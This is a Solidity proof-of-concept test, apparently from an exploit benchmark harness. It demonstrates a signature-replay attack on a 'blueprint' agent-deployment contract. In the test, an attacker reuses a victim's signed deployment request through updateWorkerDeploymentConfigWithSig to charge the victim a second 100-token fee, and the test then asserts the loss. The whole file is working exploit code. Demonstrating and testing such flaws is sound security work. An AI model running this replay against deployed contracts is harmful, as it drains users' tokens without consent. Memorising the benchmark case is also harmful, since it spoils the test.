// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_420_L05_r1 is ExhibitHarness {
    address victim;
    address attacker;
    bytes32 projectId;
    string base64Proposal = "base64proposal";
    string serverURL = "app.crestal.network";
    uint256 constant COST = 100e18;

    function exploit() internal override {
        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);
        projectId = keccak256("proj-l05");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _adminSetup();
        _fundVictim();

        (bytes32 requestID, bytes memory sig) = _victimCreatesAgent();

        vm.prank(address(0xCAFE));
        blueprint.submitDeploymentRequest(projectId, requestID);

        uint256 before = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, base64Proposal, sig
        );
        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(before - afterBal, COST, "victim not charged again");
    }

    function _adminSetup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _victimCreatesAgent() private returns (bytes32 requestID, bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
        vm.prank(victim);
        requestID = blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, address(0), serverURL, address(mockToken), sig
        );
    }
}
